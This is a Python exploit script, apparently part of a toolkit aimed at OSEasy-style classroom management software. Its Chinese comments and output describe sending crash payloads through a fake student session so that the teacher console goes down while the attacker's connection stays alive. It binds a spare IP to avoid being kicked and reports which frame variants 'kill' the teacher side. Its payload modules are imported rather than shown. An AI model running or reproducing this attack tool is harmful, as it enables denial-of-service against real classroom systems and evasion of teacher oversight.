# -*- coding: utf-8 -*-
"""实验工具：把崩溃载荷塞进「已建立的学生会话」的合法帧里，看教师端是否同样崩。

为什么单独一个脚本：这一步要先确认可行性，再决定要不要做成产品功能。判定标准是
「投递之后还能不能收到教师端的帧」，而不是「再连一次」——后者本身就是一条新连接，
会用同一个 IP 把被测会话踢掉，把结论搅乱（这正是要绕开的行为）。

用法::

    # 用临时第二 IP 建会话，避免踢掉本机真实学生会话
    python3 tools/crash_probe.py --host 10.13.0.200 --src-ip 10.13.0.250

    # 明知本机没有学生会话时才允许用本机地址
    python3 tools/crash_probe.py --host 10.13.0.200 --allow-local-ip

结论怎么读：

* `answered` —— 投递后仍收到教师端的帧，说明这一路喂不进崩溃代码；
* `silent`   —— 投递后再无任何帧；配合 `session=alive` 才是「教师端没了、我们这条还在」；
* `unknown`  —— 投递前就没有帧，判活不可靠（日志里会说明）。
"""
from __future__ import annotations

import argparse
import os
import sys
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from oseasy_toolkit.domain import crashpayload as CP
from oseasy_toolkit.features.crash import viasession as VS
from oseasy_toolkit.features.proto9003.student import (StudentClient,
                                                       StudentOptions)


def _print(text):
    print(text, flush=True)


def main(argv=None):
    ap = argparse.ArgumentParser(description="经学生会话投递崩溃载荷（实验）")
    ap.add_argument("--host", required=True, help="教师端 IP")
    ap.add_argument("--port", type=int, default=CP.DEFAULT_PORT)
    ap.add_argument("--src-ip", default="", help="本连接绑定的源地址（建议用临时第二 IP）")
    ap.add_argument("--allow-local-ip", action="store_true",
                    help="允许用本机地址建会话（会踢掉本机同 IP 的现有学生会话）")
    ap.add_argument("--wait", type=float, default=3.0, help="每次投递后等帧的秒数")
    ap.add_argument("--variant", default="all",
                    choices=["all"] + [k for _n, k in VS.VARIANTS])
    ap.add_argument("--seat", type=int, default=10)
    args = ap.parse_args(argv)

    if not args.src_ip.strip() and not args.allow_local_ip:
        _print("拒绝执行：不给 --src-ip 就会用本机地址建会话，"
               "教师端会先踢掉本机同 IP 的现有连接。")
        _print("要么给一个临时第二 IP（--src-ip 10.13.0.250），要么明确加 --allow-local-ip。")
        return 2

    frames = {"last": 0.0, "count": 0}

    def on_frame(cmd=None, f1=None, f2=None, f3=None, payload=None):
        frames["last"] = time.time()
        frames["count"] += 1

    opts = StudentOptions(server="%s:%d" % (args.host, args.port),
                          seat=args.seat, src_ip=args.src_ip.strip() or None)
    client = StudentClient(opts, on_log=lambda t, tag="info": _print("  [学生] %s" % t),
                           on_frame=on_frame)
    _print("连接 %s:%d（源 %s）…" % (args.host, args.port, args.src_ip or "本机"))
    try:
        client.start()
    except OSError as exc:
        _print("连接失败：%s" % exc)
        return 1

    round_data = CP.build_round()
    _print("本轮路径：%s" % round_data["path"])
    for row in VS.describe(round_data):
        _print("  变体 %-34s cmd=0x%02X %d 字节" % (row["name"], row["cmd"], row["bytes"]))

    time.sleep(0.5)
    baseline = frames["count"]
    _print("投递前收到的帧：%d（0 = 判活不可靠，结果会标 unknown）" % baseline)

    sender = VS.SessionSender(client, frames=lambda: frames["last"], wait=args.wait)
    wanted = [k for _n, k in VS.VARIANTS] if args.variant == "all" else [args.variant]
    results = []
    for kind in wanted:
        name = dict((k, n) for n, k in VS.VARIANTS)[kind]
        before = frames["count"]
        res = sender.send_one(round_data, kind)
        after = frames["count"]
        if baseline == 0:
            verdict = "unknown"
        elif after > before or frames["last"] > time.time() - args.wait:
            verdict = "answered"
        else:
            verdict = "silent"
        res.update({"name": name, "verdict": verdict, "frames": after - before})
        results.append(res)
        _print("[%-9s] %-34s 发送 %4d 字节，等候 %.1fs，期间回帧 %d"
               % (verdict, name, res["sent"], args.wait, after - before))
        if verdict == "silent":
            _print("            → 教师端不再回帧；会话仍%s"
                   % ("在" if client.sock is not None else "已断"))
            break

    _print("" * 0)
    _print("汇总：")
    for res in results:
        _print("  %-9s %s" % (res["verdict"], res["name"]))
    alive = any(r["verdict"] == "silent" for r in results)
    if alive:
        _print("结论：这一路能把教师端打死，且本会话仍在 —— 可作为「同连接投递」的候选。")
        _print("      再跑一次确认可复现，并核对教师端监控画面里没有掉线标记。")
    elif results and all(r["verdict"] == "answered" for r in results):
        _print("结论：三种帧都没有喂进崩溃代码，D 路不通；改用临时第二 IP 新建连接（A 路）。")
    else:
        _print("结论：判活不可靠（教师端本来就不回帧），换 --wait 或换判据再试。")
    try:
        client.stop()
    except Exception:
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())